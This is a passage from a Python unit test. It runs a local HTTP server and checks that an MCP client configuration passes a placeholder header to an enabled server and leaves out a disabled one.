                self.wfile.write(payload)

        srv = HTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        (home.HOME / "mcp.json").write_text(json.dumps({"mcpServers": {
            "web": {"url": f"http://127.0.0.1:{srv.server_port}/mcp", "headers": {"X-Key": "secret"}},
            "off": {"command": "false", "enabled": False}}}))
        self.assertEqual(mcp.use("web"), ("echo()", False))
        self.assertEqual(mcp.use("web", "echo", {}), ("secret", False))
        self.assertNotIn("off", mcp.specs())
        srv.shutdown()
        (home.HOME / "mcp.json").write_text('{"mcpServers": {}}')


if __name__ == "__main__":
    unittest.main()
